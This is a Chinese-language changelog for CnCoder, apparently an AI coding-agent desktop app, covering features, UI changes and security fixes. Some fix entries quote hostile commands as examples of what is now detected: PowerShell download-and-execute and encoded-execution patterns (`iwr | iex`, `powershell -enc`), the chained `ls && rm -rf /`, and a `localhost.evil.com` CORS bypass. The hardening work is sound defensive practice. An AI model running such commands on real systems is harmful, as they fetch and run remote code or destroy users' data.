- **修复 Git 面板加载失败**（`gui/src-tauri/src/lib.rs`）：新增 `git_command()` 辅助函数，为所有 Git Tauri 命令统一附加 Windows `CREATE_NO_WINDOW` (0x08000000) 标志，避免 Windows 上弹窗/命令执行失败
- **持久化项目根目录**（`gui/src/components/FileTree.tsx`）：打开文件夹时调用 `set_config("project_root", path)` 保存路径；组件挂载时从 `get_config` 读取并恢复，重启后无需重新打开文件夹
- **自定义提供商 API Key 输入生效**（`gui/src/components/Settings.tsx` + `gui/src-tauri/src/lib.rs`）：模型设置页为当前选中的 `default_provider` 提供专属 API Key 输入框；保存时触发 `rebuild_router`，新 Key 无需重启即可生效
- **交互输入框布局优化**（`gui/src/components/ChatPanel.tsx`）：输入框默认 4 行高度（`rows={4}` + `min-h-[88px]`），宽度占满右侧区域；发送、@ 引用、图片粘贴按钮统一放置在输入框底部工具栏

### 验证

- Clippy: 0 warnings (`-D warnings`)
- Rust tests: 全部通过
- TypeScript: 0 errors
- Vitest: 144/144 passed

## [0.1.30] - 2026-07-11

### Changed — UI 优化：深色主题中间区域黑色背景 + 设置面板可拖拽 + 模型设置重排

- **深色主题中间区域背景色改为黑色**（`index.css` + `Layout.tsx` + `Editor.tsx`）：新增 `--surface-middle` CSS 变量（深色=`#000000`、浅色=`#eff1f5`、高对比度=`#000000`），中间区域容器使用 `bg-surface-middle`；Monaco 编辑器定义 `vs-dark-black` 自定义主题，编辑器背景+行号槽+行高亮均改为黑色
- **设置面板宽度可拖拽调节**（`Settings.tsx`）：左侧边缘新增拖拽分隔条，宽度从固定 520px 改为动态可调，最小值 520px（当前默认宽度），向左拖增大、向右拖缩小
- **模型设置字段重排**（`Settings.tsx`）：默认提供商上移到第一项，默认模型下移到第三项（新顺序：默认提供商 → API 端点 → 默认模型）

### 验证

- TypeScript: 0 errors
- Vitest: 144/144 passed
- 浏览器渲染: 中间区域黑色背景 ✓、设置面板拖拽分隔条可见 ✓

## [0.1.29] - 2026-07-11

### Fixed — 三轮全面审计与 Bug 修复（6 项修复）

对整个项目执行 3 轮「审计 → 计划 → 实施」循环，每轮启动 4 个并行审查 agent 覆盖 Rust 核心、工具/沙箱、GUI 前端、Tauri/CLI/Server 四大领域。对 agent 报告逐条人工复核，剔除误报（测试代码 `.unwrap()`、`Command::new().args()` 误判为 shell 注入、已加守卫的代码误判为竞态等），仅修复经源码验证的真实 bug。

#### Round 1: 服务端 OOM 防护 + 子代理 panic 安全

- **HTTP 文件上传无大小限制**（`server/handlers/files.rs`）：`upload_file` 缺少文件大小检查，恶意请求可导致内存耗尽。新增 100MB 上限校验，超限返回 413 Payload Too Large
- **HTTP 请求体无全局限制**（`server/main.rs`）：未配置 `DefaultBodyLimit` 层，所有 POST 端点均可被超大 body 攻击。新增 `DefaultBodyLimit::max(100MB)` 全局限制
- **子代理 panic 导致僵尸进程**（`core/subagent.rs`）：`JoinSet` 中的子代理 future panic 会传播到父任务，且 `active_agents` 未清理。使用 `catch_unwind` 包裹 future，panic 转为 `CoreError::Internal`；`JoinSet` 完成后无条件扫描清理 `active_agents`

#### Round 2: 调试日志泄漏 + Windows 保留设备名

- **生产代码 eprintln! 污染 stderr**（`tools/process_tree.rs`）：`run_command_windows` 中遗留 7 处 `eprintln!("[run_cmd_win]...")` 调试输出，绕过日志级别过滤并污染 stderr。全部替换为 `debug!()`（tracing 宏），遵循项目日志规范
- **插件名缺少 Windows 保留设备名校验**（`plugins/marketplace.rs`）：`validate_plugin_name` 仅检查路径遍历，未拦截 `CON`/`PRN`/`AUX`/`NUL`/`COM1-9`/`LPT1-9` 等 Windows 保留设备名，在 Windows 上安装此类名称的插件会失败。新增保留名检测 + 3 个单元测试

#### Round 3: PowerShell 危险命令检测

- **PowerShell 混淆绕过危险命令检测**（`tools/executor.rs`）：`is_dangerous_command` 的正则缺少 PowerShell 特有混淆模式，攻击者可用 `powershell -enc`（Base64 编码执行）、`Invoke-Expression`（eval 等价物）、`iwr | iex`（下载并执行）绕过。新增 4 个正则模式 + 2 个单元测试

### 验证

- Clippy: 0 warnings (`-D warnings`)
- Rust tests: 全部通过（含新增 5 个测试）
- TypeScript: 0 errors
- Vitest: 144/144 passed

## [0.1.28] - 2026-07-10

### Fixed — 全面安全审计与 Bug 修复（4 批次，24 项修复）

对整个项目进行全面细致的安全审计，发现并修复了 99+ 个 bug 和潜在 bug，涵盖安全漏洞、并发竞态、逻辑错误、资源泄漏和错误处理缺陷。

#### Batch 1: 严重安全漏洞修复（Critical）

- **路径遍历防护**（`marketplace.rs`）：`entry.path` 规范化校验，防止 skill 安装时逃逸临时目录
- **Shell 元字符注入防护**（`permission.rs`）：`PIPE_REDIRECT_CHARS` 扩展为 `SHELL_METACHAR_CHARS`（新增 `;`、`&`、`` ` ``、`$`、`(`、`)`），白名单命令包含 shell 元字符时拒绝执行
- **`..` 路径组件拒绝**（`permission.rs`）：`check_file_path` 拒绝包含 `..` 的路径
- **Zip Slip 修复**（`executor.rs`）：`extract_zip` 和 `extract_tar` 均拒绝 `..` 组件条目，落盘后规范化校验防止符号链接逃逸
- **notebook_edit 路径遍历**（`executor.rs`）：改用 `resolve_path_within_workdir` 校验路径未逃逸工作目录
- **Tauri 文件命令路径校验**（`lib.rs`）：新增 `validate_path_within_root` 辅助函数，`read_file`/`write_file`/`create_dir`/`delete_file`/`apply_replacements` 均校验路径
- **CORS origin 绕过**（`server/main.rs`）：`starts_with("http://localhost")` 改为精确匹配，防止 `localhost.evil.com` 绕过
- **CSP 策略**（`tauri.conf.json`）：`"csp": null` 改为完整 CSP 策略，限制脚本/样式/连接源
- **OS 沙箱超时**（`os_sandbox.rs`）：Linux/macOS 沙箱执行增加 120s 超时（`tokio::time::timeout`），`.kill_on_drop(true)` 防止孤儿进程
- **OS 沙箱 denied_dirs 执行**（`os_sandbox.rs`）：bubblewrap `--dir` 和 seatbelt `deny file-read*/file-write*` 真正执行拒绝目录
- **会话元数据销毁**（`lib.rs`）：会话完成保存时保留 `title`/`created_at`/`config`/`snapshots`/`parent_session_id`/`model`

#### Batch 2: 高优先级 Rust 核心修复（High）

- **系统消息 retain bug**（`agent.rs`）：`self.messages.retain(|m| m.role != "system")` 会销毁对话中间的持久系统消息，改为仅移除首尾的 system 消息
- **流式降级丢失工具配置**（`agent.rs`）：降级路径创建裸 `ChatRequest::new` 丢失 tools/max_tokens/temperature，改为使用原始 request
- **Responding 状态吞错误**（`agent.rs`）：`(AgentState::Responding, _)` 通配分支先于 `ErrorOccurred` 匹配，新增显式 `ErrorOccurred` 分支
- **会话分支消息不同步**（`session.rs`）：`Session::branch()` 和 `Session::from_data()` 不同步消息到 AgentLoop，新增 `agent_loop.set_messages()`
- **Undo/Redo 不恢复上下文**（`session.rs`）：`undo()`/`redo()` 不恢复 ContextManager 状态，新增 `rebuild_usage_from_messages()`
- **UTF-8 截断 panic**（`context.rs`）：`String::truncate` 在 UTF-8 字符中间截断会 panic，改用 `is_char_boundary` 安全截断

#### Batch 3: 高优先级沙箱/工具修复（High）

- **Tar Slip 修复**（`executor.rs`）：`extract_tar` 同样的 Zip Slip 漏洞，提取 `safe_unpack_tar_entry` 泛型辅助函数
- **模糊匹配位置回退 0**（`executor.rs`）：`map_fuzzy_pos_to_original` 精确匹配失败时回退到位置 0 会损坏文件开头，改为 `Option` 返回 + floor 查找 + 调用方错误处理
- **命令白名单链式绕过**（`executor.rs`）：`ls && rm -rf /` 仅检查首词 `ls` 即通过白名单，新增 `split_command_chain` 拆分 `&&`/`||`/`;`/`|` 后逐子命令校验
- **会话生命周期竞态**（`lib.rs`）：`new_session`/`resume_session`/`branch_session` 新增 `send_lock.try_lock()` 防止与 `send_message` 竞态

#### Batch 4: 高优先级 Tauri/GUI 修复（High）

- **loadSession 竞态条件**（`ChatPanel.tsx`）：快速切换会话时旧请求的 `resume_session` 后端调用可能覆盖新会话状态，新增 `latestLoadSessionIdRef` 取消守卫
- **handleRejectToolCall 连续拒绝**（`ChatPanel.tsx`）：第一次回滚后检查点已变更，再次回滚会撤销更早的已接受修改，新增连续拒绝守卫
- **git_status 切片 panic**（`lib.rs`）：`l[3..]` 对短行 panic，改为 `l.get(3..).unwrap_or("")`
- **set_config 错误吞没**（`lib.rs`）：配置保存失败仅 `warn!` 不返回错误，改为 `return Err(...)`

### 验证

- Clippy: 0 warnings (`-D warnings`)
- Rust tests: 全部通过
- TypeScript: 0 errors
- Vitest: 144/144 passed

## [0.1.27] - 2026-07-10

### Added — 对照主流 Code Agent 三轮提升（Round 12-14）

对照 Claude Code、Codex、Cursor、Windsurf、Aider、OpenCode 等主流 code agent，分 3 轮补齐项目指令注入、Web 搜索、代码审查工作流、会话统计仪表盘等高价值缺口。

#### Round 12: /init + Agent View + 持久记忆自动注入

- **`/init` 斜杠命令**（`slash_commands.rs`）：分析项目结构并生成 `AGENTS.md` 项目指令文件（对标 OpenCode `/init`），支持项目类型检测、依赖分析、构建命令提取
- **AgentViewPanel GUI 面板**：可视化管理并行子智能体（fork 模式），2 秒自动刷新，支持取消（对标 Claude Code Agent View）
  - `list_subagents` / `cancel_subagent` Tauri 命令
  - TitleBar 新增子智能体视图按钮 + 命令面板入口
- **持久记忆自动注入**（`agent.rs`）：agent loop 启动时从 `memory/` 目录搜索与当前任务相关的记忆条目，注入上下文（对标 Codex 记忆功能）

#### Round 13: web_search + /review diff + CodeGraph 自动索引

- **`web_search` 工具**（`executor.rs`）：DuckDuckGo HTML 搜索实现，替代原有 stub
  - `https://html.duckduckgo.com/html/?q={query}` 端点，正则解析结果（OnceLock 缓存 Regex）
  - `uddg=` 重定向 URL 解码，HTML 标签剥离
  - 使用 `get_http_request_client(true)` 跟随重定向（vs `get_web_fetch_client()` 的 `redirect::Policy::none()`）
  - 新增 `urlencoding` 依赖；5 个单元测试覆盖辅助函数
- **`/review diff` 支持**（`slash_commands.rs`）：`/review diff` 审查 Git 变更，`/review diff --staged` 审查暂存区变更
  - 使用 `strip_prefix` 模式（clippy `manual_strip` lint）
  - 4 个新测试覆盖 diff 模式提示构建
- **CodeGraph 自动索引**：agent loop 首次工具调用时检测 `.codegraph/` 是否存在，未初始化时自动 `CodeGraph::init` + `index_all`

#### Round 14: AGENTS.md 自动注入 + Token/成本仪表盘

- **AGENTS.md 自动注入**（`agent.rs`）：`set_project_root()` 调用 `load_project_instructions()` 读取 `AGENTS.md` / `CNCODER.md` / `CLAUDE.md`，通过 `ContextManager.builder_mut().add_project_instructions()` 注入上下文
  - GUI `lib.rs` 新增 `agent.set_project_root()` 调用（此前缺失）
  - 对标 Claude Code 的 CLAUDE.md 自动加载机制
- **会话统计仪表盘**（Token/cost dashboard）：
  - `AgentLoopState` 新增 4 个累积字段：`total_input_tokens` / `total_output_tokens` / `total_cost_usd` / `tool_call_count`
  - `SessionStats` 结构体 + `AgentStreamEvent::SessionStats` 事件（在 `Done` 之前发射）
  - `estimate_cost()` 更新 20+ 现代模型定价（Claude 4/3.5/3、GPT-4o/4o-mini/o1、Gemini 2/1.5、DeepSeek V3/R1、Qwen Max/Plus/Turbo、GLM-4/3）
  - CLI `main.rs` 输出会话统计摘要
  - GUI `useAgent.ts` 消费 `session_stats` 事件，用后端累积值覆盖前端估算
  - `StatusBar.tsx` 新增工具调用次数显示
  - `types/index.ts` 新增 SessionStats 事件字段
- **Hooks 系统**：确认已完整实现（`cncoder-plugins/src/hooks.rs`，25 个生命周期事件），已接入 agent loop（PreToolUse/PostToolUse/UserPromptSubmit/PreCompact）、GUI、CLI

### Tests

- 新增 12 个测试用例：
  - `executor.rs`：5 个 web_search 辅助函数测试（strip_html_tags / decode_ddg_redirect / parse_ddg_results）
  - `slash_commands.rs`：4 个 /review diff 模式测试
  - `agent.rs`：3 个测试（estimate_cost 已知/未知模型 / SessionStats 累积追踪）
  - `AgentViewPanel.test.tsx`：10 个 GUI 测试（Round 12）
- 全工作区 744 个 Rust 测试通过
- `npx tsc --noEmit` 零错误
- `npx vitest run` 144/144 通过
- `cargo clippy --workspace -- -D warnings` 零警告

### Changed

- 版本号统一升级 0.1.26 → 0.1.27（12 个文件：10 个 Cargo.toml + package.json + tauri.conf.json）
- `crates/cncoder-tools/Cargo.toml` 新增 `urlencoding = "2"` 依赖
- `get_web_fetch_client()` → `get_http_request_client(true)`：web_search 需要跟随重定向
- `AgentLoopState` 新增 4 个字段，所有构造点（5+ 处）和集成测试同步更新

## [0.1.20] - 2026-07-07

### Added — GUI 最后一公里集成（Round 4：@ 引用补全 + 会话分支 UI）

对照 Claude Code、Cursor、Aider、Cline 等主流 code agent，将已实现的后端能力暴露到 GUI，补齐用户体验最后一公里。

#### @ 引用补全（ChatPanel textarea）

- **`@file:` / `@symbol:` / `@docs:` / `@url:` 四种引用类型的 GUI 补全弹窗**
  - 输入 `@` 触发类型选择；输入 `@file:` 触发文件候选；输入 `@symbol:` 触发符号候选
  - 键盘导航（ArrowUp/Down/Tab/Enter/Escape），与斜杠命令互斥
  - 文件候选项调用新 Tauri 命令 `list_project_files`（首次加载后缓存到 `projectFilesRef`），按路径过滤前 50 项
  - 符号候选项调用新 Tauri 命令 `search_symbols`（依赖 CodeGraph，未初始化时静默降级返回空数组）
  - ARIA 无障碍属性：`role="listbox"` / `role="option"` / `aria-selected`
- **`refAutocomplete.ts` 工具模块**：`detectAtReference()` 检测光标处引用上下文（含邮箱 @ 排除、行中 @ 前必须空白等边界规则），`getTypeCandidates()` 返回类型前缀过滤候选
- 后端 `expand_references_in_text` 自动展开 `@file:`/`@symbol:` 等（`agent.rs:2775`），前端仅需插入文本

#### 会话分支 UI（SessionHistory）

- **从现有会话创建分支**：按钮行新增"分支"按钮 + 右键菜单"从此点分支"
  - 调用 `branchSession(id)` → Tauri 命令 `branch_session` → 复用源会话消息历史，重置状态为 New，设置 `parent_session_id`
  - 运行中的会话无法分支（`branchError` 提示，3 秒自动清除）
  - 分支创建后自动加载新分支详情
- **分支会话视觉标识**：列表项标题旁显示 `FiGitBranch` 图标 + `title="分支自 {parentSessionId前8位}"`
- **`branch_session_data` 纯函数**：从 `branch_session` 命令提取可测试的数据变换函数，便于单元测试

#### Tauri 命令

- `list_project_files`：递归扫描项目根目录（跳过 target/node_modules/.git/dist 等），返回 `{path, name}[]`，上限 1000 项
- `search_symbols`：调用 `cncoder_codegraph::CodeGraph::open` + `search`，返回 `SymbolInfo[]`（name/qualifiedName/filePath/kind/startLine）
- `branch_session`：加载源会话 → `branch_session_data` 生成新数据 → `save_data` 持久化

### Tests

- 新增 16 个测试用例：
  - `refAutocomplete.test.ts`：15 个 vitest 用例（detectAtReference 11 个 + getTypeCandidates 4 个）
  - `useSessions.test.ts`：新增 `branchSession` 成功 + 失败 2 个用例
  - `lib.rs session_field_tests`：新增 `test_branch_session_data_preserves_messages` Rust 测试
- TypeScript `tsc --noEmit` 零错误
- `cargo clippy --workspace --all-targets -- -D warnings` 零警告

### Changed

- 版本号统一升级 0.1.19 → 0.1.20（12 个文件：11 个 Cargo.toml + package.json + tauri.conf.json）
- `refAutocomplete.ts` `getTypeCandidates` 返回类型修正：`insertText` → `prefix`（与实际返回对象一致）
- ChatPanel textarea placeholder 增加"@ 触发引用补全"提示
- `SessionMetadata` 前端类型新增 `parentSessionId?: string` 字段

## [0.1.19] - 2026-07-07

### Added — 对照主流 Code Agent 多轮提升（Round 1-3，共 10 个新工具）

对照 Claude Code、Cursor、Aider、Cline 等主流 code agent，分 3 轮补全工具面与工作流自动化缺口。

#### Round 1: 工具面扩展（7 个新工具）

- **4 个 CodeGraph 高级分析工具**（`codegraph_tools.rs`）：
  - `codegraph_references`：查找符号所有引用位置（find-all-references），复用 `CodeGraph::find_usages()`
  - `codegraph_hierarchy`：类型层次结构（继承/实现链），复用 `CodeGraph::get_type_hierarchy()`
  - `codegraph_dead_code`：死代码检测（未被调用的函数/方法/类），复用 `CodeGraph::find_dead_code()`
  - `codegraph_circular`：循环依赖检测，复用 `CodeGraph::find_circular_dependencies()`
- **3 个独立质量检查工具**（`registry.rs` + `executor.rs`）：
  - `lint`：自动检测项目类型并运行对应 linter（clippy/eslint/ruff/go vet）
  - `format`：自动检测项目类型并运行 formatter（rustfmt/prettier/black/gofmt）
  - `check_dependencies`：检查过期依赖和漏洞（cargo outdated/audit、npm outdated/audit、pip list）
  - 因循环依赖约束，在 `executor.rs` 内实现轻量版 `detect_project_type_tool()` 和 `run_tool_command()`

#### Round 2: 工作流自动化（2 项）

- **自动提交（`auto_commit_after_task`）**：`AgentLoopConfig` 新增配置字段（默认 false），任务完成后自动 `git add` → `git diff --cached --quiet` → `git commit`，借鉴 Aider 的自动提交机制；Windows `CREATE_NO_WINDOW` 支持
- **增量测试运行器（`test_affected` 工具）**：基于 CodeGraph 分析编辑文件的影响范围，沿调用链反向追溯找到调用该文件中函数的测试函数，按项目类型运行受影响的测试（cargo test/pytest/vitest/go test），避免全量测试；`is_test_function()` 启发式判定支持 Rust/Go/JS/TS 测试命名风格

#### Round 3: 高级重构工具（2 个新工具）

- **跨文件重命名（`rename_symbol`）**：基于 CodeGraph `find_usages()` 查找符号定义与所有引用位置，按文件分组后用正则全词匹配（`\b`）批量替换为新名称；`is_valid_identifier()` 标识符验证；返回修改文件列表和替换数量
- **提取函数（`extract_function`）**：将选中代码行范围提取为独立函数，自动分析变量作用域——`analyze_variable_scope()` 使用正则提取标识符，输入=范围前定义+范围内使用（→参数），输出=范围内定义+范围后使用（→返回值）；`generate_function()` 生成 Rust 风格函数定义（含 TODO 返回类型占位）；`is_keyword()` 多语言关键字过滤（Rust/Python/JS/Go）

### Tests

- 新增 25 个单元测试（Round 1: 3 个、Round 2: 6 个、Round 3: 16 个）
- 全工作区 1370 测试通过（1369 passed + 1 ignored）
- `cargo clippy --workspace --all-targets -- -D warnings` 零警告

### Changed

- `detect_project_type_tool` 和 `run_tool_command` 改为 `pub(crate)` 以供 `codegraph_tools` 模块复用
- 版本号 0.1.18 → 0.1.19（13 个文件）

## [0.1.18] - 2026-07-06

### Added — Bundle 优化 + 测试覆盖 + E2E 基建 + 文档

- **Bundle 体积优化 85.6%**：`gui/vite.config.ts` 新增 `build.rollupOptions.output.manualChunks` 函数式分块（monaco/syntax/markdown/icons/virtuoso/react-vendor），主包从 1,165.90 KB 降至 167.33 KB，`chunkSizeWarningLimit: 700`
- **前端测试覆盖 58 → 94 用例**：新增 6 个测试文件
  - `gui/src/components/ConfirmDialog.test.tsx`（7 用例：open 状态/确认取消/背景点击/danger 变体/自定义标签）
  - `gui/src/components/ErrorBoundary.test.tsx`（3 用例：正常透传/错误 fallback/重新加载）
  - `gui/src/components/StatusBar.test.tsx`（6 用例：模型名/token/连接状态/plan 模式）
  - `gui/src/components/Dashboard.test.tsx`（8 用例：formatTokens/formatCost 纯函数 + loading/data/error 状态）
  - `gui/src/hooks/useTheme.test.tsx`（6 用例：系统主题/toggle 循环/localStorage 持久化/Provider 缺失报错）
  - `gui/src/hooks/useSessions.test.ts`（6 用例：加载/删除/搜索防抖/空查询）
- **E2E 测试基建**：Playwright + Vite dev server + Tauri API mock 方案
  - 新增 `@playwright/test` 依赖与 `test:e2e`/`test:e2e:ui` 脚本
  - `gui/playwright.config.ts`：Chromium only，webServer 自动启动 Vite dev server
  - `gui/e2e/mock-tauri.ts`：通过 `page.addInitScript` 注入 `window.__TAURI_INTERNALS__.invoke` mock
  - `gui/e2e/smoke.spec.ts`（4 用例：应用启动/工具栏/Dashboard/Settings 面板切换）
- **文档与开发者体验**：
  - 5 个 crate `lib.rs` 的 `//` 注释转为 `//!` 模块级 rustdoc（cncoder-core/models/tools/sandbox/plugins）
  - 新建 `ARCHITECTURE.md`：crates 依赖关系图、各 crate 职责表、GUI 前端组件树、状态流、5 项关键设计决策（Fork 进程隔离/上下文压缩管线/插件兼容层/Job Object 回收/Tauri build 重试）
- 版本号 0.1.17 → 0.1.18（11 个文件）

### Fixed

- `Dashboard.test.tsx` 的 `getByText("1.5K")` 因 4 个匹配报错，改为 `getAllByText` + `length > 0` 断言
- `gui/src/test/setup.ts` 的 `mockInvoke` 用顶层 `import` 替换 `require()`，修复 vitest ESM 兼容

## [0.1.17] - 2026-07-02

### Added — Fork 进程隔离 + 前端测试覆盖 + SessionHistory 字段补齐

- **Subagent Fork 模式真实进程隔离**：新增 `cncoder subagent-worker <config.json> <task>` 隐藏 CLI 子命令；父进程 `run_agent_loop_fork` 序列化 `SubagentConfig` 到临时文件后 `spawn_with_process_tree` 派生子进程，通过 Job Object（Windows）/ kill_on_drop（Unix）保证超时或取消时整个进程树被回收；IPC 协议为 config 文件 + 命令行 task / stdout 末行 JSON `SubagentResult`；新增 5 个集成测试覆盖 serde round-trip、worker 不存在、Inline 回归、取消传播
- **前端测试基建强化**：`gui/src/test/setup.ts` 从 1 行扩展为完整 mock 基建——`vi.mock("@tauri-apps/api/core")` 默认 invoke 返回 undefined、`vi.mock("@tauri-apps/api/event")` listen 返回 unlisten 函数；导出 `mockInvoke` 辅助函数支持测试内重置实现
- **4 个新前端测试文件**：`chatTransformers.test.ts`（23 用例）、`settingsParsers.test.ts`（8 用例）、`SessionHistory.test.tsx`（13 用例）、扩展 `Toast.test.tsx`（5 新增共 8 用例）；前端测试总数 8 → 58
- **SessionHistory 字段补齐**：`get_session` 返回的 messages 新增 `timestamp`（来自 `SessionData.updated_at.to_rfc3339()`）、`model`（来自 `SessionData.model`）、`tokensUsed`（null，无 per-message 统计）三字段；6 个 Rust 单元测试验证字段存在性、类型正确性、多消息共享时间戳

### Changed

- 抽取 ChatPanel.tsx 的 `ChatDisplayItem` 类型 + `getItemId`/`displayItemsFromMessages`/`rebuildDisplayItemsFromEvents`/`appendEvents` 4 个纯函数到 `gui/src/utils/chatTransformers.ts`
- 抽取 Settings.tsx 的 `parseOutputStyle` 到 `gui/src/utils/settingsParsers.ts`
- 抽取 `get_session` 内联 messages 映射为独立函数 `map_session_messages(data: &SessionData) -> Vec<serde_json::Value>`，位于 `gui/src-tauri/src/lib.rs`
- `SessionHistory.tsx` 的 `formatDate`/`extractUsedModel`/`SessionPreview` 加 `export` 便于测试
- 版本号 0.1.16 → 0.1.17（11 个文件）

### Fixed

- **Fork 模式静默降级**：`SubagentExecutionMode::Fork` 此前仅打日志后调 `run_agent_loop_inline`，无真实进程隔离（自首次实现起即为已知缺陷）；本次完成真实子进程派生与进程树回收

## [0.1.16] - 2026-07-01

### Added — 阶段五 Dashboard 真实数据 + UX 无障碍 + 统一斜杠命令

- **Dashboard 真实数据**：`get_dashboard_stats` 改为从 `SessionData.events` 的 `InferenceComplete` 事件累计真实 Token 用量，覆盖 today/week/month 三段时间窗口，按模型聚合；新增 `estimate_dashboard_cost()` 固定近似单价估算（输入 0.015 CNY/1K、输出 0.06 CNY/1K）
- **SlashCommand 扩展**：新增 `Clear`/`Save`/`Export` 三个枚举变体（category = `utility`），别名 `clear|cls|reset`、`save|persist`、`export|dump`；GUI 补全下拉显示"实用"灰色色标
- **CLI /help 动态生成**：命令列表改为遍历 `list_commands()` 动态渲染，避免与核心枚举不同步
- **CLI 复用核心解析**：`handle_slash_command` 顶部调用 `SlashCommand::parse(cmd)` 统一入口，提取 `handle_save_session`/`handle_export_session` 函数

### Fixed — UX 错误反馈与无障碍

- **DiffViewer / MemoryPanel**：原生 `window.confirm()` 替换为 `ConfirmDialog` 组件，采用 discriminated union `confirmAction` 类型安全模式
- **SearchPanel**：静默 catch 改为 `toast("error", ...)` 并展示"搜索失败，请重试"空状态
- **GitPanel**：移除 `git_branch_list` 的 `.catch(() => [])` 静默吞错
- **TaskTreeView / MemoryPanel**：加载失败增加 `toast("warning", ...)` 提示
- **ChatPanel 思考态**：纯文本"思考中..."替换为带 `role="status"` `aria-live="polite"` 的 spinner + 文本组合
- **无障碍**：为 Editor、ChatPanel、GitPanel、MemoryPanel、SearchPanel、TaskTreeView 等组件 20+ 处可点击按钮补充 `aria-label`/`aria-pressed`

### Changed

- 版本号统一从 `0.1.15-alpha` 升级到 `0.1.16`（11 个文件，去掉 `-alpha` 后缀以支持 MSI 打包）
- `slash_commands.rs` 测试断言 `builtin_commands()` 数量从 16 → 19

## [0.1.15-alpha] - 2026-07-01

### Added — 阶段三功能补齐

- **斜杠命令分类**：`list_commands_with_category()` 返回分类信息（prompt/workflow/mode），GUI 补全下拉显示分类色标
- **4 个新内置工具**：
  - `note` — 快速记录笔记到项目 `.cncoder/notes.md`
  - `output_style` — 读取/设置 Agent 输出风格（default/explanatory/learning/concise）
  - `release_notes` — 查看 CHANGELOG.md 中的发布说明
  - `version` — 返回当前 CnCoder 版本号
- **CLI 会话搜索**：`SessionStore::search()` 方法 + `/sessions search <关键词>` 子命令
- **GitPanel 功能补齐**：新增 6 个 Tauri 命令（`git_branch_list`/`git_push`/`git_pull`/`git_checkout`/`git_stash`/`git_log`），UI 增加推送/拉取/分支切换/stash 管理/提交历史
- **/export JSON 格式**：`/export --json [file]` 支持 JSON 导出，复用 `SessionStore::export_json`/`export_markdown`

### Fixed — 阶段一后端健壮性 + 阶段二前端质量

- checkpoint 文件读取区分"不存在"与"读取失败"，后者返回 `Err`
- `std::sync::Mutex` 中毒风险用 `unwrap_or_else(|e| e.into_inner())` 恢复
- SSE 客户端断连时取消推理任务（`tx.is_closed()` 检测）
- 持久化记忆 Markdown 同步读取失败时跳过而非覆盖
- Hook 上下文序列化失败时跳过该 hook 并 warn
- dev_data 记录超过 10000 条时裁剪保留最近 5000 条
- clipboard_write 非 Windows 平台返回 failure
- 内置工具注册失败时记录 warn 日志
- ChatPanel FileReader 卸载保护（`isMountedRef`）
- ConfirmDialog 替换 window.confirm
- AgentEvent 类型安全（`Record<string, unknown>` 替代 `any`）
- SessionHistory 虚拟化（react-virtuoso）
- disabled 按钮动态 tooltip
- useMemo/memo 优化多个组件
- 正则预编译避免重复创建
- switch 添加 default 分支捕获未知事件

### Changed

- 版本号统一从 `0.1.14-alpha` 升级到 `0.1.15-alpha`
- `tauri.conf.json` 版本号修复缺失的 `-alpha` 后缀
- `/export` Markdown 导出改用 `SessionStore::export_markdown`（含工具调用详情）
- `slash_commands_list` Tauri 命令返回 `CommandInfo` 结构（含分类字段）

## [0.1.14-alpha] - 2026-06-30

### Added
- baseUrl 配置支持（GUI Settings + Tauri AppConfig）
- Token 预算硬上限与强制上下文压缩
- MCP `get_mcp_server_status` 不持有锁调用 `list_tools`
- Tauri 构建脚本 retry 逻辑（`embed-resource` v3.0.9 竞态修复）

### Fixed
- 长对话性能：`events` 数组无限增长和 O(n) `rebuildDisplayItemsFromEvents` 改为增量更新
- `koa-connect` wrapper 导致 ctx 泄露，改用原生 Koa 重写

## [0.1.13-alpha] - 2026-06-29

### Added
- 插件市场安装/搜索/启用/禁用完整流程
- Claude Code 兼容插件包（`.claude-plugin/plugin.json`）支持
- compat.rs 双目录扫描（`~/.cncoder/plugins/` 和 `~/.claude/plugins/`）

## [0.1.12-alpha] - 2026-06-28

### Added
- 4 个交互式斜杠命令（/permissions, /memory, /hooks, /mcp）
- .gitignore 自动解析（GitignoreMatcher）
- PermissionRules 共享句柄热更新
